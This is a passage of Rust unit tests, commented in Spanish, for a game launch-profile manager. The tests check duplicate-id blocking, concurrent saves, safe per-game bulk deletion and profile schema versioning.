              {"id":"d","name":"A","appid":1,"game_name":"J","enabled_params":[],"selected_community_recs":[],"selected_engine_recs":[],"force_proton":false,"expert_mode":false,"manual_command":null,"use_manual_command":false,"notes":null,"command":null,"created_at":"","updated_at":"","order":0},
              {"id":"d","name":"B","appid":1,"game_name":"J","enabled_params":[],"selected_community_recs":[],"selected_engine_recs":[],"force_proton":false,"expert_mode":false,"manual_command":null,"use_manual_command":false,"notes":null,"command":null,"created_at":"","updated_at":"","order":1}
            ]}"#,
        );
        e
    }

    #[test]
    fn un_id_duplicado_se_detecta() {
        let _e = entorno_con_duplicado("duplicado-detecta");
        let leida = leer_coleccion().expect("leer");
        let amb = ids_ambiguos(&leida.data);
        assert_eq!(amb.len(), 1);
        assert!(amb.contains("d"));
        // Los dos se conservan: no se fusionan ni se borran.
        assert_eq!(leida.data.profiles.len(), 2);
    }

    #[test]
    fn actualizar_un_id_duplicado_se_bloquea_sin_cambiar_nada() {
        let e = entorno_con_duplicado("duplicado-update");
        let antes = e.leer();
        // Se pasa una identidad **válida**: el bloqueo por id ambiguo tiene que producirse
        // aunque el destino sea correcto, no porque falte el juego.
        let err = update_profile(
            "d".to_string(),
            IdentidadDeJuego::Steam { appid: 1 },
            "Renombrado".to_string(),
            vec![],
            vec![],
            vec![],
            false,
            false,
            None,
            false,
            None,
            None,
        )
        .expect_err("un id ambiguo no se puede actualizar");
        assert!(err.contains("más de un perfil"), "{}", err);
        assert_eq!(e.leer(), antes);
    }

    #[test]
    fn borrar_un_id_duplicado_se_bloquea_y_no_borra_los_dos() {
        let e = entorno_con_duplicado("duplicado-delete");
        let antes = e.leer();
        let err = delete_profile("d".to_string()).expect_err("un id ambiguo no se puede borrar");
        assert!(err.contains("más de un perfil"), "{}", err);
        assert_eq!(e.leer(), antes, "no puede desaparecer ninguno de los dos");
    }

    #[test]
    fn exportar_un_id_duplicado_se_bloquea() {
        let _e = entorno_con_duplicado("duplicado-export");
        let err = export_profile("d".to_string(), String::new())
            .expect_err("un id ambiguo no se puede exportar por separado");
        assert!(err.contains("más de un perfil"), "{}", err);
    }

    #[test]
    fn la_exportacion_completa_conserva_los_duplicados() {
        let e = entorno_con_duplicado("duplicado-export-todos");
        let destino = e.dir.join("salida.json");
        export_all_profiles(destino.display().to_string()).expect("exportar todos");
        let contenido = fs::read_to_string(&destino).expect("leer exportación");
        let valor: serde_json::Value = serde_json::from_str(&contenido).expect("json");
        let lista = valor.as_array().expect("la exportación es un array plano");
        assert_eq!(lista.len(), 2, "los dos duplicados deben exportarse");
    }

    // ---- Concurrencia ----

    #[test]
    fn n_guardados_concurrentes_conservan_sus_n_efectos() {
        let _e = Entorno::nuevo("concurrentes");
        const N: usize = 8;

        // Se ejercita el **comando real** (`save_profile`), no la transacción a pelo: si se
        // llamara a `transaccion_perfiles` directamente, el test pasaría aunque `save_profile`
        // se saltara la transacción, que es justo lo que hay que descartar.
        let mut hijos = Vec::new();
        for i in 0..N {
            hijos.push(std::thread::spawn(move || {
                save_profile(
                    IdentidadDeJuego::Steam { appid: 100 },
                    format!("perfil-{}", i),
                    100,
                    "Juego".to_string(),
                    vec![],
                    vec![],
                    vec![],
                    false,
                    false,
                    None,
                    false,
                    None,
                    None,
                )
            }));
        }

        // Se recoge **cada** resultado: ni se descarta ni se da por bueno en bloque.
        let mut ids_confirmados = Vec::new();
        for h in hijos {
            let r = h.join().expect("el hilo no debe entrar en pánico");
            let perfil = r.expect("cada guardado concurrente debe confirmarse");
            assert!(
                perfil.id.starts_with("100_"),
                "el id debe derivarse del AppID: {}",
                perfil.id
            );
            ids_confirmados.push(perfil.id);
        }
        assert_eq!(ids_confirmados.len(), N);

        // Los N ids confirmados son distintos entre sí.
        let unicos: std::collections::HashSet<_> = ids_confirmados.iter().collect();
        assert_eq!(unicos.len(), N, "dos guardados confirmaron el mismo id");

        let leida = leer_coleccion().expect("releer");
        assert_eq!(leida.data.profiles.len(), N, "cada guardado debe seguir ahí");

        // Cada id confirmado está en disco, y no hay ninguno de más.
        let en_disco: std::collections::HashSet<_> =
            leida.data.profiles.iter().map(|p| p.id.clone()).collect();
        for id in &ids_confirmados {
            assert!(en_disco.contains(id), "se ha perdido el guardado {}", id);
        }

        // Contenido exacto: cada perfil conserva su nombre y su identidad. No se compara
        // por posición: los hilos terminan en orden arbitrario y el orden de la lista es el
        // de inserción, no el del índice del bucle.
        let mut nombres_en_disco: Vec<String> =
            leida.data.profiles.iter().map(|p| p.name.clone()).collect();
        nombres_en_disco.sort();
        let mut esperados: Vec<String> = (0..N).map(|i| format!("perfil-{}", i)).collect();
        esperados.sort();
        assert_eq!(nombres_en_disco, esperados, "se han alterado los nombres");
        for p in &leida.data.profiles {
            assert_eq!(
                p.identidad,
                Some(IdentidadDeJuego::Steam { appid: 100 }),
                "identidad alterada en {}",
                p.id
            );
        }
    }

    // ==================== Borrado colectivo por juego ====================

    /// Crea un perfil del juego indicado y devuelve su id.
    fn crear_perfil_de(juego: IdentidadDeJuego, nombre: &str, appid: u32) -> String {
        let p = save_profile(
            juego,
            nombre.to_string(),
            appid,
            "Juego".to_string(),
            vec![],
            vec![],
            vec![],
            false,
            false,
            None,
            false,
            None,
            None,
        )
        .expect("perfil de prueba");
        p.id
    }

    #[test]
    fn borrar_sin_asociacion_protege_grupo_y_colisiones() {
        let _e = Entorno::nuevo("borrado-sin-asociacion");
        let asociado = crear_perfil_de(IdentidadDeJuego::Steam { appid: 440 }, "uno", 440);
        let mut data = leer_coleccion().unwrap().data;
        let mut historico = data.profiles[0].clone();
        historico.identidad = None;
        historico.id = "historico".to_string();
        data.profiles.push(historico.clone());
        save_profiles_data(&data).unwrap();
        assert!(borrar_perfiles_sin_asociacion(vec![]).is_err());
        assert!(borrar_perfiles_sin_asociacion(vec![asociado.clone()]).is_err());
        assert!(borrar_perfiles_sin_asociacion(vec![historico.id.clone(), historico.id.clone()]).is_err());
        data.profiles.push(historico.clone());
        save_profiles_data(&data).unwrap();
        assert!(borrar_perfiles_sin_asociacion(vec![historico.id.clone()]).is_err());
        data.profiles.pop();
        data.profiles[1].id = asociado.clone();
        save_profiles_data(&data).unwrap();
        assert!(borrar_perfiles_sin_asociacion(vec![asociado.clone()]).is_err());
        assert_eq!(leer_coleccion().unwrap().data.profiles.len(), 2);
        data.profiles[1].id = historico.id.clone();
        save_profiles_data(&data).unwrap();
        let resultado = borrar_perfiles_sin_asociacion(vec![historico.id.clone()]).unwrap();
        assert_eq!(resultado.ids_eliminados, vec![historico.id]);
        assert_eq!(resultado.eliminados, 1);
        let quedan = leer_coleccion().unwrap().data.profiles;
        assert_eq!(quedan.len(), 1);
        assert_eq!(quedan[0].id, asociado);
    }

    #[test]
    fn borrar_los_perfiles_de_un_juego_borra_solo_los_suyos() {
        let _e = Entorno::nuevo("borrado-colectivo-basico");
        let este = IdentidadDeJuego::Externo {
            lanzador: "lutris".to_string(),
            espacio: None,
            id: "eslabong".to_string(),
        };
        let otro = IdentidadDeJuego::Externo {
            lanzador: "heroic".to_string(),
            espacio: Some("epic".to_string()),
            id: "tattoo".to_string(),
        };
        let a = crear_perfil_de(este.clone(), "uno", 0);
        let b = crear_perfil_de(este.clone(), "dos", 0);
        crear_perfil_de(otro.clone(), "ajeno", 0);

        let r = borrar_perfiles_del_juego(este.clone(), vec![a.clone(), b.clone()])
            .expect("debe borrar");
        assert_eq!(r.eliminados, 2);
        assert_eq!(r.restantes, 1);
        assert_eq!(r.juego_id, este.clave().unwrap());
        // El resultado acredita **qué** ids se borraron, no solo cuántos.
        let mut devueltos = r.ids_eliminados.clone();
        devueltos.sort();
        let mut esperados = vec![a, b];
        esperados.sort();
        assert_eq!(devueltos, esperados);

        // El perfil del **otro** juego sigue ahí: no se borra por aproximación.
        let quedan = leer_coleccion().expect("leer").data.profiles;
        assert_eq!(quedan.len(), 1);
        assert_eq!(quedan[0].name, "ajeno");
    }

    #[test]
    fn borrar_los_perfiles_de_un_juego_no_toca_los_historicos_sin_asociacion() {
        let _e = Entorno::nuevo("borrado-colectivo-historicos");
        let juego = IdentidadDeJuego::Steam { appid: 440 };
        let id_nuevo = crear_perfil_de(juego.clone(), "nuevo", 440);

        // Un perfil histórico: sin identidad, no pertenece a ningún juego acreditado.
        let mut data = leer_coleccion().expect("leer").data;
        let mut historico = data.profiles[0].clone();
        historico.id = "historico".to_string();
        historico.name = "Viejo".to_string();
        historico.identidad = None;
        data.profiles.push(historico);
        save_profiles_data(&data).expect("escribir histórico");

        let r = borrar_perfiles_del_juego(juego, vec![id_nuevo])
            .expect("debe borrar el acreditado");
        assert_eq!(r.eliminados, 1);

        let quedan = leer_coleccion().expect("leer").data.profiles;
        assert_eq!(quedan.len(), 1);
        assert_eq!(quedan[0].name, "Viejo", "el histórico se conserva");
    }

    #[test]
    fn borrar_los_perfiles_de_un_juego_rechaza_una_identidad_sin_acreditar() {
        let _e = Entorno::nuevo("borrado-colectivo-sin-identidad");
        crear_perfil_de(IdentidadDeJuego::Steam { appid: 440 }, "uno", 440);
        let antes = leer_coleccion().expect("leer").data.profiles.len();

        // `SinIdentidad` no puede borrar «los perfiles» de nada.
        let err =
            borrar_perfiles_del_juego(IdentidadDeJuego::SinIdentidad, vec!["x".to_string()])
                .unwrap_err();
        assert!(err.contains("no tiene una identidad acreditada"), "{}", err);

        // Y un externo sin id tampoco.
        let err = borrar_perfiles_del_juego(
            IdentidadDeJuego::Externo {
                lanzador: "lutris".to_string(),
                espacio: None,
                id: String::new(),
            },
            vec!["x".to_string()],
        )
        .unwrap_err();
        assert!(err.contains("no es válida") || err.contains("no tiene"), "{}", err);

        assert_eq!(
            leer_coleccion().expect("leer").data.profiles.len(),
            antes,
            "un rechazo no cambia nada"
        );
    }

    #[test]
    fn borrar_los_perfiles_de_un_juego_no_borra_si_el_conjunto_cambio() {
        let _e = Entorno::nuevo("borrado-colectivo-cambio");
        let juego = IdentidadDeJuego::Steam { appid: 440 };
        let uno = crear_perfil_de(juego.clone(), "uno", 440);
        let dos = crear_perfil_de(juego.clone(), "dos", 440);

        // El usuario confirmó esos dos, pero entretanto se añadió un tercero.
        crear_perfil_de(juego.clone(), "tres", 440);

        let err = borrar_perfiles_del_juego(juego, vec![uno, dos]).unwrap_err();
        assert!(err.contains("han cambiado"), "{}", err);
        assert_eq!(
            leer_coleccion().expect("leer").data.profiles.len(),
            3,
            "no se borra nada a medias"
        );
    }

    #[test]
    fn borrar_los_perfiles_de_un_juego_sin_perfiles_no_toca_nada() {
        let _e = Entorno::nuevo("borrado-colectivo-vacio");
        crear_perfil_de(IdentidadDeJuego::Steam { appid: 440 }, "uno", 440);

        let otro = IdentidadDeJuego::Steam { appid: 730 };
        let err = borrar_perfiles_del_juego(otro, vec!["ajeno".to_string()]).unwrap_err();
        assert!(err.contains("no tiene ningún perfil"), "{}", err);
        assert_eq!(leer_coleccion().expect("leer").data.profiles.len(), 1);
    }

    #[test]
    fn borrar_los_perfiles_de_un_juego_se_bloquea_si_hay_ids_ambiguos() {
        let _e = Entorno::nuevo("borrado-colectivo-ambiguos");
        let juego = IdentidadDeJuego::Steam { appid: 440 };
        let id = crear_perfil_de(juego.clone(), "uno", 440);

        // Se duplica el id a mano: la colección antigua lo permitía.
        let mut data = leer_coleccion().expect("leer").data;
        let mut copia = data.profiles[0].clone();
        copia.name = "gemelo".to_string();
        data.profiles.push(copia);
        save_profiles_data(&data).expect("escribir duplicado");

        let err = borrar_perfiles_del_juego(juego, vec![id]).unwrap_err();
        assert!(err.contains("identificadores repetidos"), "{}", err);
        assert_eq!(
            leer_coleccion().expect("leer").data.profiles.len(),
            2,
            "no se repara ni renumera nada por nuestra cuenta"
        );
    }

    #[test]
    fn borrar_los_perfiles_de_un_juego_distingue_dos_externos_con_appid_cero() {
        let _e = Entorno::nuevo("borrado-colectivo-externos");
        // Dos juegos externos distintos con el mismo AppID técnico 0.
        let uno = IdentidadDeJuego::Externo {
            lanzador: "lutris".to_string(),
            espacio: None,
            id: "uno".to_string(),
        };
        let dos = IdentidadDeJuego::Externo {
            lanzador: "lutris".to_string(),
            espacio: None,
            id: "dos".to_string(),
        };
        let id_uno = crear_perfil_de(uno.clone(), "de uno", 0);
        crear_perfil_de(dos.clone(), "de dos", 0);

        let r = borrar_perfiles_del_juego(uno, vec![id_uno]).expect("borra solo el suyo");
        assert_eq!(r.eliminados, 1);

        let quedan = leer_coleccion().expect("leer").data.profiles;
        assert_eq!(quedan.len(), 1);
        assert_eq!(quedan[0].name, "de dos");
    }

    // F25: un fallo de escritura no deja el borrado a medias ni miente sobre el resultado.
    #[test]
    fn el_borrado_colectivo_no_deja_nada_a_medias_si_falla_la_escritura() {
        let turno = CERROJO_DE_PRUEBAS.lock().unwrap_or_else(|e| e.into_inner());
        let base = std::env::temp_dir().join(format!(
            "thoriapp-f64b-ajuste-borrado-escritura-{}",
            std::process::id()
        ));
        let _ = fs::remove_dir_all(&base);
        fs::create_dir_all(&base).expect("carpeta");
        let colision = base.join("profiles");
        fs::write(&colision, "no soy un directorio").expect("fichero de bloqueo");
        fijar_dir_de_pruebas(Some(colision.clone()));

        // No hay colección legible: el comando falla y no devuelve un resultado falso.
        let r = borrar_perfiles_del_juego(
            IdentidadDeJuego::Steam { appid: 440 },
            vec!["lo-que-sea".to_string()],
        );
        assert!(r.is_err(), "sin poder escribir no puede decir que borró");
        assert_eq!(
            fs::read_to_string(&colision).expect("leer"),
            "no soy un directorio",
            "el fichero de bloqueo sigue intacto"
        );

        fijar_dir_de_pruebas(None);
        drop(turno);
        let _ = fs::remove_dir_all(&base);
    }

    // F25: dos borrados colectivos compatibles a la vez (juegos distintos) conservan lo
    // confirmado por cada uno: el cerrojo serializa y ninguno pisa al otro.
    #[test]
    fn dos_borrados_colectivos_compatibles_a_la_vez_conservan_lo_confirmado() {
        let _e = Entorno::nuevo("borrado-colectivo-concurrente");
        let uno = IdentidadDeJuego::Steam { appid: 440 };
        let dos = IdentidadDeJuego::Steam { appid: 730 };
        let a1 = crear_perfil_de(uno.clone(), "uno-a", 440);
        let a2 = crear_perfil_de(uno.clone(), "uno-b", 440);
        let b1 = crear_perfil_de(dos.clone(), "dos-a", 730);
        let b2 = crear_perfil_de(dos.clone(), "dos-b", 730);

        let h1 = std::thread::spawn(move || borrar_perfiles_del_juego(uno, vec![a1, a2]));
        let h2 = std::thread::spawn(move || borrar_perfiles_del_juego(dos, vec![b1, b2]));
        let r1 = h1.join().expect("hilo 1");
        let r2 = h2.join().expect("hilo 2");

        // Ambas pueden tener éxito (se serializan) o una puede ver el conjunto cambiado,
        // pero **nunca** se borra algo no confirmado ni se queda la colección a medias.
        let quedan = leer_coleccion().expect("leer").data.profiles;
        for r in [&r1, &r2] {
            if let Ok(ok) = r {
                assert_eq!(ok.eliminados, ok.ids_eliminados.len());
            }
        }
        let borrados = r1.iter().chain(r2.iter()).flat_map(|r| r.ids_eliminados.clone()).count();
        assert_eq!(quedan.len(), 4 - borrados, "el recuento final cuadra con lo devuelto");
        assert!(
            quedan.iter().all(|p| p.name.starts_with("uno") || p.name.starts_with("dos")),
            "solo quedan perfiles de los dos juegos"
        );
    }

    // F25: mismo número, distinto conjunto. Es el caso que el conteo no detecta: se
    // sustituye un perfil por otro y `confirmados == actuales` en tamaño.
    #[test]
    fn borrar_los_perfiles_de_un_juego_aborta_si_cambio_el_conjunto_con_el_mismo_tamano() {
        let _e = Entorno::nuevo("borrado-colectivo-sustitucion");
        let juego = IdentidadDeJuego::Steam { appid: 440 };
        let uno = crear_perfil_de(juego.clone(), "uno", 440);

        // El usuario confirmó `uno`; entretanto `uno` se borró y se guardó `otro`, así que
        // hay igual cantidad de perfiles (uno) pero **no es el mismo**. Se reescribe el id
        // del perfil existente: el conjunto cambia y el tamaño no.
        let mut data = leer_coleccion().expect("leer").data;
        data.profiles[0].id = "otro-distinto".to_string();
        data.profiles[0].name = "otro".to_string();
        save_profiles_data(&data).expect("escribir sustitución");

        let err = borrar_perfiles_del_juego(juego, vec![uno]).unwrap_err();
        assert!(err.contains("han cambiado"), "{}", err);

        let quedan = leer_coleccion().expect("leer").data.profiles;
        assert_eq!(quedan.len(), 1, "no se borra nada a medias");
        assert_eq!(quedan[0].name, "otro", "el sustituto sigue ahí");
    }

    #[test]
    fn borrar_los_perfiles_de_un_juego_rechaza_ids_repetidos_en_la_solicitud() {
        let _e = Entorno::nuevo("borrado-colectivo-ids-repetidos");
        let juego = IdentidadDeJuego::Steam { appid: 440 };
        let uno = crear_perfil_de(juego.clone(), "uno", 440);

        let err = borrar_perfiles_del_juego(juego, vec![uno.clone(), uno.clone()]).unwrap_err();
        assert!(err.contains("más de una vez"), "{}", err);
        assert_eq!(
            leer_coleccion().expect("leer").data.profiles.len(),
            1,
            "no se borra nada"
        );
    }

    #[test]
    fn borrar_los_perfiles_de_un_juego_rechaza_un_conjunto_vacio() {
        let _e = Entorno::nuevo("borrado-colectivo-vacio-confirmado");
        let juego = IdentidadDeJuego::Steam { appid: 440 };
        crear_perfil_de(juego.clone(), "uno", 440);

        let err = borrar_perfiles_del_juego(juego, vec![]).unwrap_err();
        assert!(err.contains("No se confirmó ningún perfil"), "{}", err);
        assert_eq!(leer_coleccion().expect("leer").data.profiles.len(), 1);
    }

    // F25: el bloqueo por duplicados es **del grupo**. Dos históricos repetidos en otro
    // juego no pueden impedir borrar un juego inequívoco.
    #[test]
    fn borrar_los_perfiles_de_un_juego_no_se_bloquea_por_duplicados_ajenos() {
        let _e = Entorno::nuevo("borrado-colectivo-duplicados-ajenos");
        let este = IdentidadDeJuego::Steam { appid: 440 };
        let ajeno = IdentidadDeJuego::Steam { appid: 730 };
        let id = crear_perfil_de(este.clone(), "mío", 440);

        // Dos perfiles de OTRO juego que comparten id entre sí.
        crear_perfil_de(ajeno.clone(), "ajeno-1", 730);
        let mut data = leer_coleccion().expect("leer").data;
        let mut copia = data.profiles[1].clone();
        copia.name = "ajeno-2".to_string();
        data.profiles.push(copia);
        save_profiles_data(&data).expect("escribir duplicados ajenos");
        assert!(!ids_ambiguos(&leer_coleccion().unwrap().data).is_empty());

        // El grupo propio está limpio: se borra sin problema.
        let r = borrar_perfiles_del_juego(este, vec![id]).expect("su grupo no es ambiguo");
        assert_eq!(r.eliminados, 1);

        let quedan = leer_coleccion().expect("leer").data.profiles;
        assert_eq!(quedan.len(), 2, "los ajenos (aunque duplicados) no se tocan");
        assert!(quedan.iter().all(|p| p.name.starts_with("ajeno")));
    }

    // Un id confirmado que pertenece a otro juego no puede colar el borrado: el conjunto
    // actual del grupo no coincide con el confirmado.
    #[test]
    fn borrar_los_perfiles_de_un_juego_rechaza_ids_de_otro_juego() {
        let _e = Entorno::nuevo("borrado-colectivo-id-ajeno");
        let este = IdentidadDeJuego::Steam { appid: 440 };
        let otro = IdentidadDeJuego::Steam { appid: 730 };
        crear_perfil_de(este.clone(), "mío", 440);
        let id_ajeno = crear_perfil_de(otro, "suyo", 730);

        let err = borrar_perfiles_del_juego(este, vec![id_ajeno]).unwrap_err();
        assert!(err.contains("han cambiado"), "{}", err);
        assert_eq!(leer_coleccion().expect("leer").data.profiles.len(), 2);
    }

    // ==================== Borrado seguro: el predicado no toca registros ajenos ====================

    /// Un perfil del juego A comparte **id** con otro del juego B. Borrar el grupo de A no
    /// puede llevarse por delante el de B: el predicado exige identidad **y** pertenencia al
    /// conjunto, y la colisión externa se rechaza sin escribir.
    #[test]
    fn el_borrado_no_toca_un_perfil_de_otro_juego_que_comparte_id() {
        let _e = Entorno::nuevo("borrado-seguro-id-de-otro-juego");
        let a = IdentidadDeJuego::Steam { appid: 440 };
        let b = IdentidadDeJuego::Steam { appid: 730 };
        let id_a = crear_perfil_de(a.clone(), "de A", 440);
        crear_perfil_de(b.clone(), "de B", 730);

        // Se fuerza que el perfil de B lleve el mismo id que el de A.
        let mut data = leer_coleccion().expect("leer").data;
        for p in data.profiles.iter_mut() {
            if p.name == "de B" {
                p.id = id_a.clone();
            }
        }
        save_profiles_data(&data).expect("escribir colisión");

        // La operación se rechaza entera: no se puede borrar sin tocar el registro ajeno.
        let err = borrar_perfiles_del_juego(a, vec![id_a.clone()]).unwrap_err();
        assert!(err.contains("no es de este juego"), "{}", err);

        let quedan = leer_coleccion().expect("leer").data.profiles;
        assert_eq!(quedan.len(), 2, "no se borra nada");
        assert!(
            quedan.iter().any(|p| p.name == "de B"),
            "el perfil del otro juego sigue íntegro"
        );
        assert!(quedan.iter().any(|p| p.name == "de A"));
    }

    /// Un perfil del juego A comparte id con un **histórico sin asociación**. El histórico no
    /// se puede acreditar como de nadie, así que tampoco se borra: se rechaza.
    #[test]
    fn el_borrado_no_toca_un_historico_sin_asociacion_que_comparte_id() {
        let _e = Entorno::nuevo("borrado-seguro-id-historico");
        let a = IdentidadDeJuego::Steam { appid: 440 };
        let id_a = crear_perfil_de(a.clone(), "de A", 440);

        // Histórico: sin identidad, mismo id.
        let mut data = leer_coleccion().expect("leer").data;
        let mut historico = data.profiles[0].clone();
        historico.name = "Viejo".to_string();
        historico.identidad = None;
        data.profiles.push(historico);
        save_profiles_data(&data).expect("escribir histórico");

        let err = borrar_perfiles_del_juego(a, vec![id_a]).unwrap_err();
        assert!(err.contains("no es de este juego"), "{}", err);

        let quedan = leer_coleccion().expect("leer").data.profiles;
        assert_eq!(quedan.len(), 2, "ni el acreditado ni el histórico se borran");
        assert!(quedan.iter().any(|p| p.name == "Viejo"), "el histórico sigue");
    }

    /// Los ids devueltos y el recuento son coherentes y **solo** cubren el grupo borrado,
    /// aunque en la colección haya duplicados ajenos con otros ids.
    #[test]
    fn el_borrado_devuelve_exactamente_los_ids_de_su_grupo() {
        let _e = Entorno::nuevo("borrado-seguro-coherencia");
        let a = IdentidadDeJuego::Steam { appid: 440 };
        let b = IdentidadDeJuego::Steam { appid: 730 };
        let a1 = crear_perfil_de(a.clone(), "a1", 440);
        let a2 = crear_perfil_de(a.clone(), "a2", 440);
        crear_perfil_de(b.clone(), "b1", 730);

        // Duplicado **ajeno**: dos perfiles de B con el mismo id entre sí, distinto de los de A.
        let mut data = leer_coleccion().expect("leer").data;
        let mut copia = data.profiles.iter().find(|p| p.name == "b1").cloned().unwrap();
        copia.name = "b2".to_string();
        data.profiles.push(copia);
        save_profiles_data(&data).expect("escribir duplicado ajeno");

        // El grupo de A es inequívoco: los duplicados de B no lo bloquean.
        let r = borrar_perfiles_del_juego(a, vec![a1.clone(), a2.clone()]).expect("borra A");

        assert_eq!(r.eliminados, 2);
        assert_eq!(r.ids_eliminados.len(), 2, "coherente con `eliminados`");
        let mut devueltos = r.ids_eliminados.clone();
        devueltos.sort();
        let mut esperados = vec![a1, a2];
        esperados.sort();
        assert_eq!(devueltos, esperados, "devuelve solo los ids de su grupo");

        let quedan = leer_coleccion().expect("leer").data.profiles;
        assert_eq!(quedan.len(), 2, "los dos de B siguen, aunque compartan id entre sí");
        assert!(quedan.iter().all(|p| p.name.starts_with('b')));
    }

    #[test]
    fn guardar_actualizar_borrar_e_importar_a_la_vez_conserva_lo_confirmado() {
        let _e = Entorno::nuevo("concurrentes-mixtos");

        // Se parte de tres perfiles con ids conocidos para poder actualizar y borrar
        // registros **distintos** en paralelo.
        for i in 0..3 {
            save_profile(
                IdentidadDeJuego::Steam { appid: 500 },
                format!("base-{}", i),
                500,
                "Juego".to_string(),
                vec![],
                vec![],
                vec![],
                false,
                false,
                None,
                false,
                None,
                None,
            )
            .expect("perfil base");
        }
        // Se identifica cada perfil por su **nombre**, no por su posición: `id_unico`
        // asigna los ids en el orden en que se crearon, y emparejar por índice ataba el
        // test a un detalle que no es el que se está probando.
        let por_nombre = |nombre: &str| -> String {
            leer_coleccion()
                .expect("leer")
                .data
                .profiles
                .iter()
                .find(|p| p.name == nombre)
                .unwrap_or_else(|| panic!("no está el perfil base {}", nombre))
                .id
                .clone()
        };
        let (id_borrar, id_actualizar, id_a_guardar) =
            (por_nombre("base-0"), por_nombre("base-1"), por_nombre("base-2"));

        let archivo = r#"[{"id":"imp1","name":"Importado","appid":500,"game_name":"J","enabled_params":[],"selected_community_recs":[],"selected_engine_recs":[],"force_proton":false,"expert_mode":false,"manual_command":null,"use_manual_command":false,"notes":null,"command":null,"created_at":"","updated_at":"","order":5,"version":2,"identidad":{"tipo":"steam","appid":500}}]"#;

        let mut hijos: Vec<std::thread::JoinHandle<(&str, Result<(), String>)>> = Vec::new();

        // Borrar un perfil.
        {
            let id = id_borrar.clone();
            hijos.push(std::thread::spawn(move || {
                ("borrar", delete_profile(id))
            }));
        }
        // Actualizar otro.
        {
            let id = id_actualizar.clone();
            hijos.push(std::thread::spawn(move || {
                let r = update_profile(
                    id,
                    IdentidadDeJuego::Steam { appid: 500 },
                    "Actualizado".to_string(),
                    vec![true],
                    vec![],
                    vec![],
                    false,
                    false,
                    None,
                    false,
                    None,
                    None,
                )
                .map(|_| ());
                ("actualizar", r)
            }));
        }
        // Guardar uno nuevo.
        hijos.push(std::thread::spawn(move || {
            let r = save_profile(
                IdentidadDeJuego::Steam { appid: 500 },
                "Nuevo".to_string(),
                500,
                "Juego".to_string(),
                vec![],
                vec![],
                vec![],
                false,
                false,
                None,
                false,
                None,
                None,
            )
            .map(|_| ());
            ("guardar", r)
        }));
        // Importar.
        {
            let contenido = archivo.to_string();
            hijos.push(std::thread::spawn(move || {
                let r = import_from_content(&contenido).map(|_| ());
                ("importar", r)
            }));
        }

        // Cada hilo devuelve su operación y su resultado: nada se da por bueno sin mirarlo.
        let mut confirmadas = Vec::new();
        for h in hijos {
            let (op, r) = h.join().expect("sin pánicos");
            r.unwrap_or_else(|e| panic!("la operación «{}» falló: {}", op, e));
            confirmadas.push(op);
        }
        assert_eq!(confirmadas.len(), 4);

        let leida = leer_coleccion().expect("releer");

        // Efectos exactos de cada operación confirmada, comprobados por **nombre**: el id
        // de un perfil borrado puede reutilizarlo un guardado posterior (`id_unico` solo
        // garantiza que no esté ocupado en ese momento), así que comprobar por id que el
        // borrado «no está» daría un falso fallo cuando otro perfil hereda ese id.
        assert!(
            !leida.data.profiles.iter().any(|p| p.name == "base-0"),
            "el borrado confirmado no se aplicó: sigue «base-0»"
        );
        assert!(
            leida
                .data
                .profiles
                .iter()
                .any(|p| p.id == id_actualizar && p.name == "Actualizado"),
            "la actualización confirmada no se aplicó"
        );
        assert!(
            !leida.data.profiles.iter().any(|p| p.name == "base-1"),
            "la actualización dejó el nombre viejo en el perfil actualizado"
        );
        assert!(
            leida.data.profiles.iter().any(|p| p.name == "Nuevo"),
            "el guardado confirmado no está"
        );
        assert!(
            leida.data.profiles.iter().any(|p| p.id == "imp1"),
            "la importación confirmada no está"
        );
        // 3 base - 1 borrado + 1 nuevo + 1 importado = 4. El id de `base-0` puede
        // reutilizarse, pero eso no crea un perfil de más.
        assert_eq!(leida.data.profiles.len(), 4);

    }

    #[test]
    fn reordenar_a_la_vez_que_se_guardan_conserva_todo() {
        let _e = Entorno::nuevo("concurrentes-reorden");

        for i in 0..3 {
            save_profile(
                IdentidadDeJuego::Steam { appid: 700 },
                format!("r-{}", i),
                700,
                "Juego".to_string(),
                vec![],
                vec![],
                vec![],
                false,
                false,
                None,
                false,
                None,
                None,
            )
            .expect("perfil");
        }
        let inverso: Vec<String> = {
            let mut ids: Vec<String> = leer_coleccion()
                .expect("leer")
                .data
                .profiles
                .iter()
                .map(|p| p.id.clone())
                .collect();
            ids.reverse();
            ids
        };

        let mut hijos = Vec::new();
        {
            let ids = inverso.clone();
            hijos.push(std::thread::spawn(move || ("reordenar", reorder_profiles(ids))));
        }
        // Guardados compatibles: no tocan nombres, así que no compiten con el reordenado.
        for i in 0..3 {
            hijos.push(std::thread::spawn(move || {
                let r = save_profile(
                    IdentidadDeJuego::Steam { appid: 700 },
                    format!("nuevo-{}", i),
                    700,
                    "Juego".to_string(),
                    vec![],
                    vec![],
                    vec![],
                    false,
                    false,
                    None,
                    false,
                    None,
                    None,
                )
                .map(|_| ());
                ("guardar", r)
            }));
        }

        for h in hijos {
            let (op, r) = h.join().expect("sin pánicos");
            r.unwrap_or_else(|e| panic!("la operación «{}» falló: {}", op, e));
        }

        let leida = leer_coleccion().expect("releer");
        // 3 iniciales + 3 guardados: no se pierde ninguno.
        assert_eq!(leida.data.profiles.len(), 6);
        let ids: std::collections::HashSet<_> =
            leida.data.profiles.iter().map(|p| p.id.clone()).collect();
        for id in &inverso {
            assert!(ids.contains(id), "el reordenado perdió {}", id);
        }
    }

    // ---- F08/F10: versionado de perfil ----

    #[test]
    fn un_perfil_nuevo_con_identidad_es_version_2() {
        let _e = Entorno::nuevo("perfil-v2");
        let p = save_profile(
            IdentidadDeJuego::Steam { appid: 440 },
            "Nuevo".to_string(),
            440,
            "TF2".to_string(),
            vec![], vec![], vec![], false, false, None, false, None, None,
        )
        .expect("guardar");
        assert_eq!(p.version, Some(2), "un perfil con identidad es v2");
        assert_eq!(p.identidad, Some(IdentidadDeJuego::Steam { appid: 440 }));
    }

    #[test]
    fn los_perfiles_historicos_sin_version_siguen_siendo_v1() {
        let e = Entorno::nuevo("historicos-v1");
        // Perfil sin campo `version`, como los anteriores a este contrato.
        e.escribir(
            r#"{"profiles":[{"id":"h1","name":"Antiguo","appid":440,"game_name":"TF2","enabled_params":[],"selected_community_recs":[],"selected_engine_recs":[],"force_proton":false,"expert_mode":false,"manual_command":null,"use_manual_command":false,"notes":null,"command":null,"created_at":"","updated_at":"","order":0}]}"#,
        );
        let leida = leer_coleccion().expect("leer");
        assert_eq!(
            leida.data.profiles[0].version,
            Some(PROFILE_SCHEMA_VERSION_V1),
            "un perfil histórico se declara v1, no la versión actual"
        );
        assert_eq!(leida.data.profiles[0].version_efectiva(), 1);
        // Y no gana identidad por el hecho de tener un appid positivo.
